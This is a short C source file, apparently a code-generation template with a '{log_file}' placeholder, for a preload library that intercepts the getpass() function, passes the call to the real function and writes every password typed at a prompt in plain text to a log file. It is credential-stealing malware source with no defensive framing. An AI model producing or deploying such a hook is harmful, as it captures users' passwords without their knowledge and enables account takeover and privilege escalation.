#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <dlfcn.h>

char *(*real_getpass)(const char *prompt);
char *getpass(const char *prompt) {
    {
    if (!real_getpass)
        real_getpass = dlsym(RTLD_NEXT, "getpass");

    char *pw = real_getpass(prompt);

    FILE *log = fopen("{log_file}", "a");
    if (log) {{
        fprintf(log, "Captured getpass input: %s\\n", pw);
        fclose(log);
    }}

    return pw;
}}